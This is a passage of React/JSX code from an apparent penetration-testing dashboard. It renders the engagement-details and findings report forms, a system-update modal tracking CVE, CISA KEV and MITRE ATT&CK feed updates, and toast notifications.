              <div style={{fontSize:11,color:'#b39ddb',letterSpacing:2,marginBottom:12}}>ENGAGEMENT DETAILS</div>
              <div style={{display:'grid',gridTemplateColumns:'repeat(auto-fill,minmax(220px,1fr))',gap:10}}>
                {[['target','Target / URL'],['client','Client Name'],['startDate','Start Date'],['endDate','End Date'],['scope','Scope'],['authorization','Authorization']].map(([k,lbl])=>(
                  <div key={k}>
                    <div style={{fontSize:9,color:'#445566',marginBottom:4,letterSpacing:1}}>{lbl.toUpperCase()}</div>
                    <input value={engagementDetails[k]||''} onChange={e=>setEngagementDetails(d=>({...d,[k]:e.target.value}))}
                      style={{width:'100%',background:'#0a0f1e',border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'6px 10px',borderRadius:4,fontSize:12,fontFamily:'monospace'}}/>
                  </div>
                ))}
              </div>
            </div>

            {/* Findings list */}
            <div style={{background:BG3,border:`1px solid ${BORDER}`,borderRadius:8,padding:16,marginBottom:16}}>
              <div style={{fontSize:11,color:'#b39ddb',letterSpacing:2,marginBottom:12}}>FINDINGS ({reportFindings.length})</div>
              {reportFindings.map((f,i)=>(
                <div key={i} style={{display:'flex',alignItems:'center',gap:10,background:'#0a0f1e',border:`1px solid ${BORDER}`,borderRadius:6,padding:'8px 12px',marginBottom:8}}>
                  <span style={{fontSize:10,color:{CRITICAL:'#ff1744',HIGH:'#ff5252',MEDIUM:'#ffd740',LOW:'#69f0ae',INFO:'#4fc3f7'}[f.severity],background:'rgba(0,0,0,.3)',padding:'2px 8px',borderRadius:10,fontWeight:700,minWidth:70,textAlign:'center'}}>{f.severity}</span>
                  <span style={{flex:1,fontSize:12}}>{f.title}</span>
                  <span style={{fontSize:10,color:'#445566'}}>{f.tool}</span>
                  <button onClick={()=>setReportFindings(fs=>fs.filter((_,j)=>j!==i))}
                    style={{background:'transparent',border:`1px solid #ff4466`,color:'#ff4466',padding:'2px 8px',borderRadius:4,cursor:'pointer',fontSize:10}}>✕</button>
                </div>
              ))}
            </div>

            {/* Add finding form */}
            <div style={{background:BG3,border:`1px solid #7c4dff40`,borderRadius:8,padding:16}}>
              <div style={{fontSize:11,color:'#b39ddb',letterSpacing:2,marginBottom:12}}>ADD FINDING</div>
              <div style={{display:'grid',gridTemplateColumns:'repeat(auto-fill,minmax(200px,1fr))',gap:10,marginBottom:10}}>
                {[['title','Title (required)'],['tool','Tool'],['target','Target'],['cvss','CVSS Score'],['cve','CVE'],['mitre','MITRE ATT&CK']].map(([k,lbl])=>(
                  <div key={k}>
                    <div style={{fontSize:9,color:'#445566',marginBottom:4,letterSpacing:1}}>{lbl.toUpperCase()}</div>
                    <input value={newFinding[k]||''} onChange={e=>setNewFinding(f=>({...f,[k]:e.target.value}))}
                      style={{width:'100%',background:'#0a0f1e',border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'6px 10px',borderRadius:4,fontSize:12,fontFamily:'monospace'}}/>
                  </div>
                ))}
                <div>
                  <div style={{fontSize:9,color:'#445566',marginBottom:4,letterSpacing:1}}>SEVERITY</div>
                  <select value={newFinding.severity} onChange={e=>setNewFinding(f=>({...f,severity:e.target.value}))}
                    style={{width:'100%',background:'#0a0f1e',border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'6px 10px',borderRadius:4,fontSize:12}}>
                    {['CRITICAL','HIGH','MEDIUM','LOW','INFO'].map(s=><option key={s}>{s}</option>)}
                  </select>
                </div>
              </div>
              {[['description','Description'],['evidence','Evidence / Proof of Concept'],['recommendation','Recommendation']].map(([k,lbl])=>(
                <div key={k} style={{marginBottom:10}}>
                  <div style={{fontSize:9,color:'#445566',marginBottom:4,letterSpacing:1}}>{lbl.toUpperCase()}</div>
                  <textarea value={newFinding[k]||''} onChange={e=>setNewFinding(f=>({...f,[k]:e.target.value}))} rows={2}
                    style={{width:'100%',background:'#0a0f1e',border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'6px 10px',borderRadius:4,fontSize:12,fontFamily:'monospace',resize:'vertical'}}/>
                </div>
              ))}
              <button onClick={()=>{
                if(!newFinding.title.trim()) return;
                setReportFindings(fs=>[...fs,{...newFinding}]);
                setNewFinding({title:'',severity:'HIGH',tool:'Manual',target:'',description:'',evidence:'',recommendation:'',mitre:'',cvss:'',cve:''});
                addLog(`[REPORT] Finding added: ${newFinding.title} (${newFinding.severity})`);
              }} style={{background:'rgba(124,77,255,.2)',border:`1px solid #7c4dff`,color:'#b39ddb',padding:'8px 20px',borderRadius:6,cursor:'pointer',fontSize:12,fontWeight:700,letterSpacing:1}}>
                + ADD FINDING
              </button>
            </div>
          </div>
        </div>
      )}

      {/* ── TELEGRAM CONNECT MODAL ───────────────────────── */}
      {showTelegram && <TelegramConnect onClose={()=>setShowTelegram(false)} />}

      {/* ── HELP & FEEDBACK MODAL ────────────────────────── */}
      {showHelp && <HelpFeedback onClose={()=>setShowHelp(false)} />}

      {/* ── INSTALL GUIDE MODAL ──────────────────────────── */}
      {showInstall && <InstallGuide onClose={()=>setShowInstall(false)} />}

      {/* ── AI PROVIDER SETTINGS MODAL ───────────────────── */}
      {showAISettings && <AIProviderSettings onClose={()=>setShowAISettings(false)} />}

      {/* ── UPDATE MODAL ─────────────────────────────────── */}
      {updateModal && (
        <div style={{position:'fixed',inset:0,background:'rgba(0,0,0,.85)',zIndex:1000,display:'flex',alignItems:'center',justifyContent:'center',padding:20}}>
          <div style={{background:'#090d18',border:`1px solid ${updateState==='done'?'#00ff88':'#00cfff'}`,borderRadius:12,width:'100%',maxWidth:640,maxHeight:'80vh',display:'flex',flexDirection:'column',overflow:'hidden'}}>
            {/* Modal header */}
            <div style={{background:'#0a0f1e',borderBottom:`1px solid ${BORDER}`,padding:'14px 20px',display:'flex',alignItems:'center',justifyContent:'space-between'}}>
              <div>
                <div style={{color:'#00cfff',fontFamily:'monospace',fontWeight:700,fontSize:13,letterSpacing:2}}>
                  {updateState==='done'?'✅ UPDATE COMPLETE':'🔄 SYSTEM UPDATE'}
                </div>
                <div style={{color:'#445566',fontFamily:'monospace',fontSize:9,marginTop:2}}>
                  CVEs · CISA KEV · MITRE ATT&CK · Tool Versions · Dashboard
                </div>
              </div>
              <div style={{display:'flex',gap:8,alignItems:'center'}}>
                {(updateState==='idle'||updateState==='done'||updateState==='error') && (
                  <button onClick={runSystemUpdate}
                    style={{background:'linear-gradient(135deg,#00cfff33,#7c4dff33)',border:'1px solid #00cfff',color:'#00cfff',padding:'5px 12px',borderRadius:4,cursor:'pointer',fontSize:10,fontFamily:'monospace',fontWeight:700}}>
                    ↻ Run Again
                  </button>
                )}
                <button onClick={()=>setUpdateModal(false)}
                  style={{background:'transparent',border:`1px solid ${BORDER}`,color:'#445566',padding:'5px 10px',borderRadius:4,cursor:'pointer',fontSize:12}}>
                  ✕
                </button>
              </div>
            </div>
            {/* Progress steps */}
            <div style={{padding:'10px 20px',borderBottom:`1px solid ${BORDER}`,display:'flex',gap:8,flexWrap:'wrap'}}>
              {['CVE Feed','CISA KEV','MITRE ATT&CK','Tool Versions','Dashboard'].map((step,i)=>{
                const done = updateLog.some(l=>l.msg.includes(`[${i+1}/5]`) && updateLog.indexOf(l) < updateLog.length-1)
                             || (updateState==='done');
                const active = updateLog.some(l=>l.msg.includes(`[${i+1}/5]`)) && !done;
                return (
                  <div key={step} style={{display:'flex',alignItems:'center',gap:4,fontSize:9,fontFamily:'monospace',
                    color: done?'#00ff88': active?'#ffd740':'#334455'}}>
                    <span>{done?'✓': active?'●':'○'}</span>
                    <span>{step}</span>
                  </div>
                );
              })}
            </div>
            {/* Log output */}
            <div style={{flex:1,overflowY:'auto',padding:'12px 20px',fontFamily:'monospace',fontSize:11}}>
              {updateLog.length===0 && (
                <div style={{color:'#334455',textAlign:'center',paddingTop:20}}>Waiting to start...</div>
              )}
              {updateLog.map((entry,i)=>(
                <div key={i} style={{color:entry.color||'#c8d8e8',lineHeight:1.7}}>
                  <span style={{color:'#334455',fontSize:9,marginRight:8}}>{entry.ts}</span>
                  {entry.msg}
                </div>
              ))}
              {(updateState==='checking'||updateState==='updating') && (
                <div style={{color:'#ffd740',animation:'blink 1s step-end infinite'}}>▌</div>
              )}
            </div>
            {/* Footer */}
            {updateState==='done' && (
              <div style={{background:'rgba(0,255,136,.06)',borderTop:`1px solid #00ff8833`,padding:'10px 20px',display:'flex',alignItems:'center',justifyContent:'space-between'}}>
                <span style={{color:'#00ff88',fontFamily:'monospace',fontSize:11}}>✅ All feeds updated — {lastUpdated}</span>
                <button onClick={()=>setUpdateModal(false)}
                  style={{background:'linear-gradient(135deg,#00ff88,#00aa55)',border:'none',color:'#001a0a',padding:'6px 16px',borderRadius:4,cursor:'pointer',fontSize:11,fontWeight:700,fontFamily:'monospace'}}>
                  CLOSE
                </button>
              </div>
            )}
          </div>
        </div>
      )}

      {/* ── TOAST NOTIFICATION ───────────────────────────── */}
      {toast && (
        <div style={{
          position:'fixed',bottom:28,right:24,zIndex:2000,
          background:'#090d18',border:`1px solid ${toast.color}`,
          borderRadius:8,padding:'12px 20px',
          fontFamily:'monospace',fontSize:12,color:toast.color,
          boxShadow:`0 0 20px ${toast.color}44`,
          animation:'slideIn .3s ease',
          display:'flex',alignItems:'center',gap:10,
        }}>
          {toast.msg}
          <button onClick={()=>setToast(null)} style={{background:'transparent',border:'none',color:'#445566',cursor:'pointer',fontSize:12}}>✕</button>
        </div>
      )}

      <style>{`
        @keyframes spin { from{transform:rotate(0deg)} to{transform:rotate(360deg)} }
        @keyframes blink { 0%,100%{opacity:1} 50%{opacity:0} }
        @keyframes slideIn { from{transform:translateY(20px);opacity:0} to{transform:translateY(0);opacity:1} }
      `}</style>
    </div>
  );
}
